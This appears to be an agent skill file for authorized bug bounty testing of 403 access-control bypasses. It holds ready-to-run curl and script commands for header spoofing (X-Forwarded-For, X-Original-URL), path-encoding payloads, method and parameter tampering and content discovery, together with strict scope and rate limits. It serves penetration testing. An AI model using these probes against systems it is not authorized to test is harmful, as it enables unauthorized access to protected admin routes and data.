---
name: 403-bypass
description: Tests 403 and access-control enforcement on authorized bug bounty and penetration-test targets, covering request-path and encoding differentials, proxy/IP/host header trust, method and parameter handling, archived and discovered routes, and confirmation of real authorization bypasses.
mode: active
---

# 403 & Access-Control Bypass

## Objective

Find and prove that a `403` (or equivalent access-denied response) can be bypassed
on one authorized target. A finding is proven by a minimal, reproducible delta: a
protected route returns protected data or a privileged action succeeds where the
baseline request was denied.

Do not chase flags or planted artifacts. This skill targets real programs: the
impact is unauthorized access to a route, record, or admin function, and the
evidence is a request/response shape, not captured data.

This is an active, single-target skill. Run it only against a host the program
lists in scope and only with authorization for forced browsing and access-control
testing. Do not chain into another phase.

A `403` can come from three different layers. Identify the layer first:

- **Application authorization** — the app knows who you are and denies the role.
  A bypass here is a real access-control finding.
- **Proxy/WAF rule** — the edge blocks a path, method, header, or payload. A
  bypass here is a WAF-rule observation unless the origin then serves protected
  data.
- **Static file server / framework router** — nginx/Apache/IIS/Tomcat/Spring
  disagree with the backend about the normalized path. A bypass here is a
  routing-differential finding.

Only the first and third usually become authorization findings. The second is
reported as hardening unless it exposes data.

## Rules of engagement

Read `AGENTS.md` and the program policy first. These rules narrow them.

- Authorization is a precondition. Record the program name, the in-scope host, and
  the policy clause that permits forced browsing and access-control testing in
  `fb.1`. If any is missing, stop and ask.
- Test only paths and hosts explicitly in scope. A `403` on an out-of-scope host
  is not a target; record it and skip.
- Read-only by default: `GET`, `HEAD`, and `OPTIONS`. `PUT`, `PATCH`, and
  `DELETE` are skipped unless `--allow-write-methods` is set and the policy
  permits state-changing verbs on that route.
- Never modify, delete, or create a record to "prove" access. One successful
  read of a protected page or object is the proof.
- Bound every sweep. `--max-requests` defaults to 80 per mode and is capped at
  500. Above 120 probes requires `--confirm-authorized`. Stop at the first
  confirmed bypass.
- Content discovery is bounded: one small wordlist, at most 500 paths, at most
  5 requests per second, at most 2 workers. No recursive brute force, no
  credential guessing, no directory-busting of a third-party CDN.
- The Wayback CDX lookup is one read-only API request per run. It is not a crawl.
- Do not use another user's cookie, token, or session. For an authenticated
  comparison, use only an account you created through `03-login-process`.
- Do not attack the WAF itself. Header, path, and method variations are
  access-control probes, not evasion for an injection payload.
- A `200` is not a finding until you confirm the body is protected content and
  not a login page, error page, WAF challenge, or another user's cached page.
  Check `Cache-Control`, `X-Cache`, `CF-Cache-Status`, and `Age` before trusting
  a hit.
- Treat cookies, tokens, `Set-Cookie` values, personal data, and any discovered
  admin content as sensitive. Never print them in chat, logs, or reports.
- Log counts, status codes, lengths, and hashes. Do not paste bodies into the log.
- Stop the run on the first confirmed impact and report through the program.

## Inputs

- `<target>`: authorized lowercase hostname, for example `app.example.com`.
- Base URL in scope, for example `https://app.example.com`.
- `workspace/<target>/` prepared by an earlier phase; create missing
  subdirectories here if needed.
- One or more protected paths that return `403` to an anonymous or low-privilege
  request. Maximum 4 paths per run.
- Optional: `workspace/<target>/auth/<label>.env` from `03-login-process` for the
  authenticated baseline.
- Optional prior evidence: `analyzed/extracted/routes.txt`,
  `reports/js_audit_summary.md`, `analyzed/2fa-bypass/`, and
  `reports/auth-bypass-summary.md`.
- Python 3 (standard library only); `curl`; optional `ffuf`, `dirsearch`, or
  `feroxbuster`.

Tooling check (redirect to the phase log):

```bash
BASE="workspace/app.example.com"
/usr/bin/mkdir -p "$BASE/logs" "$BASE/analyzed/403-bypass" "$BASE/reports"
{
  /usr/bin/python3 --version
  /usr/bin/command -v curl
  /usr/bin/command -v ffuf || /usr/bin/true
  /usr/bin/command -v dirsearch || /usr/bin/true
  /usr/bin/command -v feroxbuster || /usr/bin/true
} >> "$BASE/logs/03d-403-bypass.log" 2>&1
```

If a discovery tool is missing, use the Wayback path and the manual checks; record
the limitation in `fb.9`.

## Read first

1. `AGENTS.md`
2. `workspace/<target>/checklist.md` (existing items only; do not overwrite)
3. `workspace/<target>/analyzed/extracted/routes.txt` if present
4. `workspace/<target>/reports/js_audit_summary.md` if present
5. `workspace/<target>/reports/auth-bypass-summary.md` and
   `reports/2fa-bypass-summary.md` if those phases ran
6. `workspace/<target>/auth/accounts.tsv` if an authenticated baseline is needed

## Output contract

| Path | Contents |
| --- | --- |
| `workspace/<target>/analyzed/403-bypass/scope.md` | Program, scope entry, authorization reference, path list |
| `workspace/<target>/analyzed/403-bypass/targets.txt` | Protected paths under test, one per line |
| `workspace/<target>/analyzed/403-bypass/baseline/baseline.tsv` | Status/length/hash/server per path |
| `workspace/<target>/analyzed/403-bypass/baseline/fingerprint.md` | App vs WAF vs router denial, headers of interest |
| `workspace/<target>/analyzed/403-bypass/headers/headers.tsv` | Header-trust matrix |
| `workspace/<target>/analyzed/403-bypass/paths/paths.tsv` | Path/encoding matrix |
| `workspace/<target>/analyzed/403-bypass/methods/methods.tsv` | Method and protocol matrix |
| `workspace/<target>/analyzed/403-bypass/params/params.tsv` | Parameter-pollution matrix |
| `workspace/<target>/analyzed/403-bypass/wayback/wayback-paths.txt` | Archived paths, query strings stripped |
| `workspace/<target>/analyzed/403-bypass/discovery/summary.md` | Wayback and content-discovery counts plus selected paths |
| `workspace/<target>/analyzed/403-bypass/confirm/confirm.tsv` | Reproduced candidates and verification result |
| `workspace/<target>/reports/403-bypass-summary.md` | Findings, evidence paths, limitations |
| `workspace/<target>/logs/03d-403-bypass.log` | Redacted operational log |
| `workspace/<target>/checklist.md` | Appended `fb.1`–`fb.9` items |

Checklist items are prefixed `fb.` so they never collide with `auth.1`–`auth.4`
(`03-login-process`), `ab.1`–`ab.9` (`03b-auth-bypass`), or `mfa.1`–`mfa.9`
(`03c-2fa-bypass`).

## Scripts

| Script | Purpose |
| --- | --- |
| `scripts/bypass403.py` | Bounded baseline, header, path/encoding, method, and parameter matrices. Raw request line preserves `//`, `..;`, `%2e`, `%2f`, and mixed case exactly as sent. |
| `scripts/wayback_paths.sh` | One read-only CDX API request; keeps unique path components, strips query strings, removes static assets, caps output |

Both scripts are rate-limited, write results at mode `0600`, and never store
response bodies. Read `--help` before use. `bypass403.py` refuses more than 120
probes without `--confirm-authorized` and caps a run at 500. `wayback_paths.sh`
caps at one API call and 500 paths by default.

The full header list and URL-payload list from the common 403 checklists are
embedded in `scripts/bypass403.py` as `IP_HEADERS`, `HOST_HEADERS`,
`URL_HEADERS`, `PATH_PAYLOADS`, and the method/parameter generators. The walkthrough
below does not re-paste them.

## External tools

These are optional. The native script covers the reproducible matrix; use an
external tool only when you need its payload set or its diff output.

| Tool | Repo | Use |
| --- | --- | --- |
| bypass-403 | <https://github.com/iamj0ker/bypass-403> | Bash header/path matrix |
| 403-bypass | <https://github.com/channyein1337/403-bypass/blob/main/403-bypass.py> | Python header/path/method matrix |
| B1pass3r | <https://github.com/nico989/B1pass3r> | Payload-based 403 checks |
| 4-ZERO-3 | <https://github.com/Dheerajmadhukar/4-ZERO-3> | Large combo payload set |
| bypasser-403 | <https://github.com/ERO-HACK/bypasser-403> | Curated 403 techniques |
| vulnerability-Checklist | <https://github.com/Az0x7/vulnerability-Checklist/blob/main/403%20Bypass/403-bypass.md> | Technique checklist and path examples |

Rules for third-party tools:

- Run them in an isolated VM or container, not on a host with your own secrets.
- Review the script before running it. Pin a commit. Do not pipe a remote install
  script into a shell.
- Pass one path at a time, a low rate, and the same in-scope cookie. Capture only
  status and response length.
- Treat a tool hit exactly like a script hit: it is a candidate until `fb.8`
  reproduces it with a clean request.
- Never let a tool fuzz an out-of-scope host, a CDN, or a third-party API.

## Triage map

Start with the observation you already have; do not run every technique.

| Observation | First technique | Step |
| --- | --- | --- |
| `403` page is app HTML with `Server: nginx` | Proxy/backend path differential | `fb.4` |
| `403` page is a Cloudflare/Akamai block | WAF rule, not authz; note and narrow | `fb.2` |
| `403` only on one exact route | Host or `X-Original-URL` rewrite | `fb.3` |
| `403` disappears with `X-Forwarded-For: 127.0.0.1` | Internal-IP trust | `fb.3` |
| `403` disappears with `Host: 127.0.0.1` | Vhost routing | `fb.3` |
| `403` disappears with `//admin`, `%2e`, `;` | Normalization differential | `fb.4` |
| `403` disappears with `%2F` inside a segment | Framework router mismatch | `fb.4` |
| `403` on GET, `200` on `OPTIONS`/`TRACE` | Method ACL gap | `fb.5` |
| `403` on GET, `200` on `POST` or override header | Method ACL gap | `fb.5` |
| `403` on `?id=2`, `200` on `?id=1&id=2` | Parser differential | `fb.6` |
| `403` on `/admin`, `200` on `/admin?debug=1` | Hidden debug flag | `fb.6` |
| Old admin path in Wayback | Archived route still routed | `fb.7` |
| `200` has `X-Cache: HIT` | Cached page, not your access | `fb.8` |
| `200` is a login page or error page | Not a bypass | `fb.8` |

## Phase steps

### fb.1 Initialize, confirm scope, collect protected paths

- [ ] `fb.1` Initialize workspace, confirm authorization, list target paths
  - Normalize `<target>`; reject `/`, `..`, whitespace, and shell metacharacters.
  - Require the workspace to be exactly `workspace/<target>`.
  - Record the program name, scope entry, and authorization/policy reference in
    `scope.md` and the log before sending an active request.
  - Confirm the policy permits forced browsing and access-control testing.
  - Collect no more than 4 protected paths for this run; validate each starts
    with `/` and stays on the in-scope host.
  - Append `fb.1`–`fb.9` only if `fb.1` is not already present.
  - artifact: `workspace/<target>/analyzed/403-bypass/scope.md`
  - log: `workspace/<target>/logs/03d-403-bypass.log`

```bash
TARGET="app.example.com"           # replace with the authorized target
BASE_URL="https://app.example.com" # replace with the in-scope base URL
BASE="workspace/$TARGET"
umask 077
LOGLINE="$(/usr/bin/date -u +%FT%TZ) phase=03d skill=403-bypass target=$TARGET"
/usr/bin/mkdir -p "$BASE/logs" \
  "$BASE/analyzed/403-bypass"/{baseline,headers,paths,methods,params,wayback,discovery,confirm} \
  "$BASE/reports"
/usr/bin/printf '%s step=fb.1 scope=recorded base=%s\n' "$LOGLINE" "$BASE_URL" \
  >> "$BASE/logs/03d-403-bypass.log"
```

`scope.md` holds four lines only: program, scope entry, authorization reference,
and the paths under test. No secrets.

Collect candidates from prior evidence without sending a request yet:

```bash
OUT="$BASE/analyzed/403-bypass"
{
  /usr/bin/grep -aoE '/(admin|internal|debug|private|manage|staff|backoffice|api/v[0-9]+)[A-Za-z0-9_./%?=&-]*' \
    "$BASE/analyzed/extracted/routes.txt" 2>/dev/null || true
  /usr/bin/grep -rhoE '"/[A-Za-z0-9_./%?=&-]{2,100}"' \
    "$BASE/raw_js" 2>/dev/null || true
} | /usr/bin/sed -e 's/^"//' -e 's/"$//' -e 's/[?#].*$//' \
  | /usr/bin/grep '^/' | /usr/bin/sort -u | /usr/bin/head -n 200 \
  > "$OUT/targets.txt"
/usr/bin/wc -l < "$OUT/targets.txt"
```

Pick 1–4 concrete paths from `targets.txt`. A path with `{id}` or `*` is not a
target until it is resolved to a real route. Record the final list in `scope.md`
and pass it to the scripts with repeated `--path`.

### fb.2 Baseline and denial fingerprint

Never run a bypass sweep before one plain request tells you what `403` looks like.

- [ ] `fb.2` Capture the baseline status, body size, and denial layer
  - Run one plain `GET` per path, anonymous and optionally authenticated.
  - Record status, length, body hash, `Server`, `Content-Type`, and redirect.
  - Save header names of interest; never save cookie values.
  - Decide whether the denial is the app, a WAF, or a router.
  - Write `baseline/baseline.tsv` and `baseline/fingerprint.md`.
  - artifact: `workspace/<target>/analyzed/403-bypass/baseline/baseline.tsv`
  - log: `workspace/<target>/logs/03d-403-bypass.log`

```bash
OUT="$BASE/analyzed/403-bypass"
/usr/bin/python3 skills/03d-403-bypass/scripts/bypass403.py \
  --base "$BASE_URL" \
  --path /admin \
  --mode baseline \
  --cookie-file "$BASE/auth/a.env" \
  --out "$OUT/baseline" \
  >> "$BASE/logs/03d-403-bypass.log" 2>&1
```

Read the fingerprint only:

```bash
/usr/bin/awk -F'\t' 'NR==1 || $1=="baseline" {print $4"\t"$5"\t"$6"\t"$11}' \
  "$OUT/baseline/baseline.tsv" | /usr/bin/column -t
```

Capture the denial headers separately for the fingerprint:

```bash
/usr/bin/curl -sS -D "$OUT/baseline/denial.headers" -o /dev/null \
  --path-as-is "$BASE_URL/admin" \
  >> "$BASE/logs/03d-403-bypass.log" 2>&1
/usr/bin/grep -iE '^(server|content-type|www-authenticate|x-powered-by|cf-ray|cf-cache-status|x-sucuri-id|x-amz-cf-id|x-cache|age):' \
  "$OUT/baseline/denial.headers" | /usr/bin/cut -c1-120
```

Write `fingerprint.md` with:

- **Layer:** app authorization, WAF/CDN rule, or router/static-server mismatch.
- **Body marker:** the phrase that identifies the denial page (for example
  `Access denied`, `Forbidden`, `Request blocked`). Record the phrase only.
- **Auth delta:** status with no cookie vs status with your own account cookie.
  A `401` anonymously and `403` authenticated is a role check, not a WAF.
- **Server stack:** `Server`, `X-Powered-By`, `Via`, `X-Cache`, CDN headers.
- **Path behavior:** `/admin`, `/admin/`, `/admin/.`, and `/admin?` in one row
  each, to see whether the router already treats them differently.

A baseline that is not `403` means this path is not a 403 target. Record the
status and pick another path; do not force a bypass narrative onto a `401`, a
`404`, or a `200`.

### fb.3 Header trust: IP, host, URL rewrite, referer

- [ ] `fb.3` Run the header-trust matrix
  - IP headers with `127.0.0.1` and other loopback/private values.
  - `Host` and `X-Forwarded-Host` overrides.
  - `X-Original-URL` / `X-Rewrite-URL` with the protected path.
  - `X-Forwarded-Port`, `X-Forwarded-Scheme`, `Forwarded`, `Referer`.
  - Record candidates by status/length/hash delta, not by body.
  - artifact: `workspace/<target>/analyzed/403-bypass/headers/headers.tsv`
  - log: `workspace/<target>/logs/03d-403-bypass.log`

```bash
OUT="$BASE/analyzed/403-bypass"
/usr/bin/python3 skills/03d-403-bypass/scripts/bypass403.py \
  --base "$BASE_URL" \
  --path /admin \
  --mode headers \
  --baseline-file "$OUT/baseline/baseline.tsv" \
  --cookie-file "$BASE/auth/a.env" \
  --rate 2 --max-requests 120 \
  --out "$OUT/headers" \
  >> "$BASE/logs/03d-403-bypass.log" 2>&1
```

Read candidates and method-only signals:

```bash
/usr/bin/awk -F'\t' 'NR==1 || $12=="candidate" || $12=="redirect" || $12=="soft-403" || $12=="method-info" \
  {print $2"\t"$5"\t"$6"\t"$12"\t"$14}' "$OUT/headers/headers.tsv" \
  | /usr/bin/column -t | /usr/bin/head -n 40
```

High-value probes and the trust pattern behind each:

| Probe | What it tests |
| --- | --- |
| `X-Forwarded-For: 127.0.0.1` | Origin allowlists the internal range |
| `X-Real-IP: 127.0.0.1` | Same, different proxy header |
| `X-Original-URL: /admin` on `GET /` | Edge routes on the rewritten URL, app authorizes on `/` |
| `X-Rewrite-URL: /admin` | IIS/ARR or reverse-proxy rewrite |
| `Host: 127.0.0.1` | Vhost picks an internal server block |
| `X-Forwarded-Host: 127.0.0.1` | Framework builds the route from the forwarded host |
| `X-Forwarded-Port: 443` | ACL is scoped to a port |
| `X-Forwarded-Scheme: https` | ACL redirects or allows only "secure" requests |
| `Referer: https://host/admin` | App trusts the referring page |
| `Forwarded: for=127.0.0.1` | RFC 7239 parser differs from `X-Forwarded-For` |

Manual reproduction of the two most common cases:

```bash
# URL rewrite: the request line stays public, the proxy routes to /admin
/usr/bin/curl -sS --path-as-is -o /dev/null -w 'rewrite=%{http_code} %{size_download}\n' \
  -H 'X-Original-URL: /admin' "$BASE_URL/"

# IP trust: the app believes the request came from loopback
/usr/bin/curl -sS --path-as-is -o /dev/null -w 'xff=%{http_code} %{size_download}\n' \
  -H 'X-Forwarded-For: 127.0.0.1' "$BASE_URL/admin"
```

A `200` with the same body hash as the denial page is `soft-403`: the status
changed but the content did not. Do not count it. A `302` to `/login` is a
redirect, not access. Confirm every candidate in `fb.8`.

If a header candidate works, retest it with the same header on a second in-scope
path and with an empty value. A bypass that only works with a specific header
value is still a finding, but the scope of the trust matters for the report.

### fb.4 Path and URL-encoding differentials

- [ ] `fb.4` Run the path/encoding matrix
  - Slash, dot-segment, semicolon, backslash, and double-encoding variants.
  - `%2e`, `%2f`, `%5c`, `%00`, `%ff`, `%09`, `%20`, `%23`, `%3f`, `%3b`.
  - Trailing dot/space, extension, case, and first-byte encoding.
  - Prefix and suffix variants from the common payload lists.
  - artifact: `workspace/<target>/analyzed/403-bypass/paths/paths.tsv`
  - log: `workspace/<target>/logs/03d-403-bypass.log`

```bash
OUT="$BASE/analyzed/403-bypass"
/usr/bin/python3 skills/03d-403-bypass/scripts/bypass403.py \
  --base "$BASE_URL" \
  --path /admin \
  --mode paths \
  --baseline-file "$OUT/baseline/baseline.tsv" \
  --cookie-file "$BASE/auth/a.env" \
  --rate 2 --max-requests 120 \
  --out "$OUT/paths" \
  >> "$BASE/logs/03d-403-bypass.log" 2>&1
```

The default budget covers the high-value core of the payload list. Run the full
list only when the policy permits this volume:

```bash
/usr/bin/python3 skills/03d-403-bypass/scripts/bypass403.py \
  --base "$BASE_URL" \
  --path /admin \
  --mode paths \
  --baseline-file "$OUT/baseline/baseline.tsv" \
  --cookie-file "$BASE/auth/a.env" \
  --rate 2 --max-requests 400 --confirm-authorized \
  --out "$OUT/paths/full" \
  >> "$BASE/logs/03d-403-bypass.log" 2>&1
```

Read candidates:

```bash
/usr/bin/awk -F'\t' 'NR==1 || $12=="candidate" || $12=="redirect" \
  {print $2"\t"$4"\t"$5"\t"$6"\t"$12}' "$OUT/paths/paths.tsv" \
  | /usr/bin/column -t | /usr/bin/head -n 40
```

What each class targets:

| Class | Examples | Layer that often disagrees |
| --- | --- | --- |
| Slash normalization | `//admin`, `/admin//`, `///admin` | nginx `merge_slashes`, Spring `//` |
| Dot segments | `/admin/.`, `/admin/..`, `/%2e/admin`, `/%2e%2e/admin` | nginx, IIS, Apache |
| Semicolon / matrix params | `/admin;`, `/admin/..;/`, `/admin;/..` | Tomcat, Spring, some Java filters |
| Encoded separators | `%2f`, `%5c`, `%252f`, `%2e%2e%2f` | CDN decodes once, origin decodes again |
| Null / control | `%00`, `%0d`, `%09`, `%ff` | Regex ACL stops at the first NUL |
| Whitespace / fragment | `%20`, `%09`, `%23`, `?`, `#` | Trim and fragment handling differ |
| Extension / backup | `.json`, `.html`, `.bak`, `~`, `.swp` | Static handler serves the file directly |
| Case | `/ADMIN`, `/Admin`, `/%61dmin`, `/a%64min` | Case-sensitive WAF regex |
| Path parameters | `/;admin`, `/;admin/`, `/something;/admin` | Servlet path parsing |
| Traversal shape | `/x/../admin`, `/x/..;/admin` | Normalization order differs |

The exact payloads are in `scripts/bypass403.py` (`PATH_PAYLOADS`) and are sent
with a raw request line, so `//`, `..;`, and `%2e` reach the server exactly as
written instead of being collapsed by a client library.

A `200` on `/admin.json` may be a static JSON file rather than the protected
route. Confirm the content in `fb.8`; an unprotected static asset is not an
authorization bypass.

### fb.5 Methods and protocol-level handling

- [ ] `fb.5` Run the method matrix within policy
  - `HEAD`, `OPTIONS`, `TRACE`, `POST`, and method-override headers.
  - `Allow` header from `OPTIONS`.
  - Absolute-form request target and `GET` with an empty body.
  - Write verbs only with `--allow-write-methods` and policy approval.
  - artifact: `workspace/<target>/analyzed/403-bypass/methods/methods.tsv`
  - log: `workspace/<target>/logs/03d-403-bypass.log`

```bash
OUT="$BASE/analyzed/403-bypass"
/usr/bin/python3 skills/03d-403-bypass/scripts/bypass403.py \
  --base "$BASE_URL" \
  --path /admin \
  --mode methods \
  --baseline-file "$OUT/baseline/baseline.tsv" \
  --cookie-file "$BASE/auth/a.env" \
  --rate 2 --max-requests 40 \
  --out "$OUT/methods" \
  >> "$BASE/logs/03d-403-bypass.log" 2>&1
```

Read method signals:

```bash
/usr/bin/awk -F'\t' 'NR==1 || $12=="candidate" || $12=="method-info" || $12=="method-not-allowed" \
  {print $2"\t"$3"\t"$5"\t"$6"\t"$12}' "$OUT/methods/methods.tsv" \
  | /usr/bin/column -t
```

Interpretation:

- `OPTIONS 200` is not access. It means the route exists and the method is
  allowed; read `Allow` and then test the listed methods.
- `TRACE 200` can reflect the request. It is an XST observation, not a 403
  bypass, unless it returns protected content.
- `HEAD 200` with a protected body size is a candidate only if a follow-up `GET`
  with the same shape also succeeds.
- `POST 200` on a route that is `403` for `GET` can be a method-ACL gap. Confirm
  that the response contains protected data or that an action succeeded.
- `X-HTTP-Method-Override: GET` on a `POST` tests frameworks and gateways that
  honor the override after the access check.

Write verbs:

```bash
# Only with written permission for state-changing methods on this exact route.
/usr/bin/python3 skills/03d-403-bypass/scripts/bypass403.py \
  --base "$BASE_URL" \
  --path /admin \
  --mode methods \
  --baseline-file "$OUT/baseline/baseline.tsv" \
  --cookie-file "$BASE/auth/a.env" \
  --rate 1 --max-requests 40 \
  --allow-write-methods \
  --out "$OUT/methods/write" \
  >> "$BASE/logs/03d-403-bypass.log" 2>&1
```

The script sends no body with write verbs. Even so, `PUT` and `DELETE` can change
state on a misconfigured route. If the policy does not explicitly allow this,
skip the write run and mark it `N/A: policy`.

### fb.6 Parameter pollution and query handling

- [ ] `fb.6` Run the parameter-handling matrix
  - Duplicate parameters in both orders.
  - `admin`, `role`, `access`, `debug`, `internal`, `test` flags.
  - `_method` / `method` overrides.
  - Array notation, null byte, encoded `&`, semicolon separators.
  - artifact: `workspace/<target>/analyzed/403-bypass/params/params.tsv`
  - log: `workspace/<target>/logs/03d-403-bypass.log`

```bash
OUT="$BASE/analyzed/403-bypass"
/usr/bin/python3 skills/03d-403-bypass/scripts/bypass403.py \
  --base "$BASE_URL" \
  --path /admin \
  --mode params \
  --baseline-file "$OUT/baseline/baseline.tsv" \
  --cookie-file "$BASE/auth/a.env" \
  --rate 2 --max-requests 120 \
  --out "$OUT/params" \
  >> "$BASE/logs/03d-403-bypass.log" 2>&1
```

Read candidates:

```bash
/usr/bin/awk -F'\t' 'NR==1 || $12=="candidate" {print $2"\t"$4"\t"$5"\t"$6"\t"$14}' \
  "$OUT/params/params.tsv" | /usr/bin/column -t | /usr/bin/head -n 40
```

Patterns to look for:

- **Duplicate parameter**: `?id=1&id=2`. One parser (WAF) checks the first value;
  the app uses the last. A denial that disappears means two parsers disagree.
- **Flag parameters**: `?debug=1`, `?internal=1`, `?admin=1`, `?isAdmin=true`.
  A hidden debug switch often disables the authorization middleware.
- **Method override in the query**: `?_method=GET` on a `POST`, or
  `?method=GET`. The router may choose a different handler after the ACL.
- **Array notation**: `?role[]=admin`. Frameworks that coerce arrays can pass an
  `in_array` or role check.
- **Separator confusion**: `%26` (encoded `&`), `;`, and `%3b` are split by
  different layers. The WAF sees one parameter, the app sees two.
- **Path in a parameter**: `?next=/admin`, `?url=/admin`, `?path=/admin`. The
  route guard checks the outer path, the handler reads the inner one.

A `200` from a debug flag is only a finding if the body contains protected data
or an administrative action is available. A debug banner is an information
disclosure candidate, not automatically an access-control bypass.

### fb.7 Archived paths and bounded content discovery

- [ ] `fb.7` Collect archived and discovered routes, then test the promising ones
  - One Wayback CDX request; keep paths only, strip query strings.
  - Bounded content discovery only if the policy permits forced browsing.
  - Manual low-noise files: `robots.txt`, `sitemap.xml`, `security.txt`.
  - Append selected paths to the next run, one or two at a time.
  - artifact: `workspace/<target>/analyzed/403-bypass/discovery/summary.md`
  - log: `workspace/<target>/logs/03d-403-bypass.log`

```bash
OUT="$BASE/analyzed/403-bypass"
/usr/bin/bash skills/03d-403-bypass/scripts/wayback_paths.sh \
  --base "$BASE_URL" \
  --out "$OUT/wayback" \
  --limit 2000 --paths-limit 500 \
  >> "$BASE/logs/03d-403-bypass.log" 2>&1
```

Read counts, then the paths that look privileged:

```bash
/usr/bin/wc -l < "$OUT/wayback/wayback-paths.txt"
/usr/bin/grep -iE 'admin|internal|debug|staff|manage|private|backup|old|v1|export|config' \
  "$OUT/wayback/wayback-paths.txt" | /usr/bin/head -n 40
```

The script drops query strings before writing, so archived tokens and user ids
are not persisted. It also removes static assets and caps the output.

Manual low-noise checks (one request each, status and length only):

```bash
for p in /robots.txt /sitemap.xml /.well-known/security.txt /.git/HEAD; do
  /usr/bin/curl -sS -o /dev/null -w "$p %{http_code} %{size_download}\n" \
    --path-as-is "$BASE_URL$p" \
    >> "$BASE/logs/03d-403-bypass.log" 2>&1
done
```

Do not download `.env`, `.git/objects`, backup archives, or database dumps.
A `200` on `/robots.txt` is not interesting by itself; the value is the paths it
lists, which you then test one at a time.

Bounded discovery, only with policy approval:

```bash
# Pick ONE tool. Keep the wordlist small and the rate low.
/usr/bin/ffuf -s -u "$BASE_URL/FUZZ" -w /path/to/small-wordlist.txt \
  -rate 5 -t 2 -timeout 10 -maxtime 120 \
  -mc 200,301,302,401,403 -of json -o "$OUT/discovery/ffuf.json" \
  >> "$BASE/logs/03d-403-bypass.log" 2>&1 || true
```

Alternatives with the same limits:

```bash
/usr/bin/dirsearch -u "$BASE_URL" -w /path/to/small-wordlist.txt \
  -t 2 --max-rate 5 --exclude-status=404 \
  -o "$OUT/discovery/dirsearch.txt" || true

/usr/bin/feroxbuster -u "$BASE_URL" -w /path/to/small-wordlist.txt \
  --rate-limit 5 --threads 2 --depth 2 --no-recursion \
  -o "$OUT/discovery/feroxbuster.txt" || true
```

Limits: wordlist at most 500 lines, at most 500 requests, at most 5 requests per
second, 2 workers, no recursion. Record the wordlist name and line count in
`discovery/summary.md`. Stop after the first protected-looking `200` and move to
`fb.8`.

Write the summary:

```markdown
# Discovery Summary — <target>

- Wayback CDX: fetched <n> rows, kept <n> unique paths
- Content discovery: <tool>, wordlist <name> (<n> lines), <n> requests
- Selected for testing: `GET /admin-old`, `GET /internal/status`
- Skipped: out-of-scope hosts, static assets, query strings
- Limitations: CDX blocked / discovery not permitted / no wordlist
```

### fb.8 Reproduce and confirm

- [ ] `fb.8` Replay every candidate with a clean request and confirm impact
  - Same host, same path, one header or one path variant at a time.
  - Anonymous vs your own authenticated request.
  - Check cache headers before trusting a `200`.
  - Read a body marker without printing the body.
  - Record a row per candidate, including `no-candidate` when none.
  - artifact: `workspace/<target>/analyzed/403-bypass/confirm/confirm.tsv`
  - log: `workspace/<target>/logs/03d-403-bypass.log`

Confirmation rules:

1. **Clean request.** Remove proxy-only headers, retry with HTTP/1.1 and
   `Connection: close`, and wait a second so a cached `403` does not mask a hit.
2. **Real content.** The response must contain data, an admin page, or a
   successful privileged action — not a login page, an error page, or another
   denial page with a `200` status.
3. **Not shared cache.** If `X-Cache: HIT`, `CF-Cache-Status: HIT`, or `Age` is
   large, the response may belong to another user. Do not use it; report a cache
   issue instead.
4. **Stable.** Repeat the request once. A one-off `200` from a load balancer or a
   rate limiter is not a finding.
5. **Own accounts only.** Any authenticated comparison uses your own test account.
   Never test another user's session.

```bash
umask 077
. "$BASE/auth/a.env" 2>/dev/null || COOKIE_HEADER=""
TMP="$(mktemp -d "${TMPDIR:-/tmp}/humus-403.XXXXXX")"
# 1) anonymous baseline
/usr/bin/curl -sS --path-as-is -D "$TMP/anon.h" -o "$TMP/anon.b" \
  -w 'anon=%{http_code} %{size_download}\n' "$BASE_URL/admin" \
  >> "$BASE/logs/03d-403-bypass.log" 2>&1
# 2) candidate shape
/usr/bin/curl -sS --path-as-is -D "$TMP/hit.h" -o "$TMP/hit.b" \
  -w 'hit=%{http_code} %{size_download}\n' \
  -H 'X-Forwarded-For: 127.0.0.1' "$BASE_URL/admin" \
  >> "$BASE/logs/03d-403-bypass.log" 2>&1
# 3) markers, counts only
/usr/bin/grep -aciE 'sign in|log in|access denied|forbidden|not authorized|request blocked' "$TMP/hit.b"
/usr/bin/grep -iE '^(cache-control|x-cache|cf-cache-status|age|vary):' "$TMP/hit.h" | /usr/bin/cut -c1-120
/usr/bin/sha256sum "$TMP/anon.b" "$TMP/hit.b" | /usr/bin/cut -c1-12
rm -rf "$TMP"
```

If the candidate is a path variant, replay the exact wire path:

```bash
/usr/bin/curl -sS --path-as-is -o /dev/null -w 'variant=%{http_code} %{size_download}\n' \
  "$BASE_URL//admin"
```

Record each result:

```bash
CONF="$BASE/analyzed/403-bypass/confirm/confirm.tsv"
[ -s "$CONF" ] || /usr/bin/printf 'label\tpath\tmethod\trequest_shape\tbaseline_status\tresult_status\tbody_delta\tcache\tresult\tconfidence\n' > "$CONF"
/usr/bin/printf 'xff-loopback\t/admin\tGET\tX-Forwarded-For: 127.0.0.1\t403\t200\tdifferent-page\tmiss\tconfirmed\tmedium\n' >> "$CONF"
chmod 600 "$CONF"
```

Use `result` values `confirmed`, `candidate`, `soft-403`, `cache-only`, or
`no-candidate`. If no candidate survives, write one `no-candidate` row so the
artifact is still verifiable.

#### WAF denial vs authorization denial

- If the bypassed page is still the WAF block page, the rule was evaded but no
  protected data was reached. Record `result=candidate`, impact `WAF rule
  bypass`, and do not call it account access.
- If the bypassed page is the app's admin page, an internal status page, or a
  data-bearing API response, record `confirmed`.
- If the page is a static backup of the protected file (`.bak`, `.old`, `~`),
  that is a source-disclosure finding, not an access-control bypass. Record the
  file type and stop reading after the first bytes/metadata that prove it.

#### Tool-assisted confirmation

Run an external tool only after the native matrix produced no answer, and only in
an isolated environment:

```bash
# Example only. Review the script and pin a commit first.
git clone --depth 1 https://github.com/Dheerajmadhukar/4-ZERO-3 /tmp/4-ZERO-3
sed -n '1,80p' /tmp/4-ZERO-3/4-ZERO-3.sh
# Then run it against ONE in-scope path, with a low rate and the same cookie.
```

The tool output is a candidate list, not evidence. Every hit goes back through the
clean replay above.

#### Impact check

Read only enough to prove the delta:

- the page title or a single record id;
- the HTTP status and body length versus baseline;
- one field that is clearly privileged (an admin menu, an internal hostname, a
  user list count).
- Do not dump the protected dataset, do not download a database, and do not use
  the access to change anything.

### fb.9 Verify outputs, report, stop

- [ ] `fb.9` Verify artifacts, write the summary, close the phase
  - Confirm every produced artifact exists and is non-zero.
  - Write `reports/403-bypass-summary.md` from local artifacts only.
  - Mark `fb.1`–`fb.9` `[x]` only when their artifacts exist and are verifiable.
  - If a step does not apply, leave it `[ ]` and add `N/A: <reason>`.
  - Redact cookies, tokens, and any personal data; report the shape, not the body.
  - Stop. Do not start another phase.
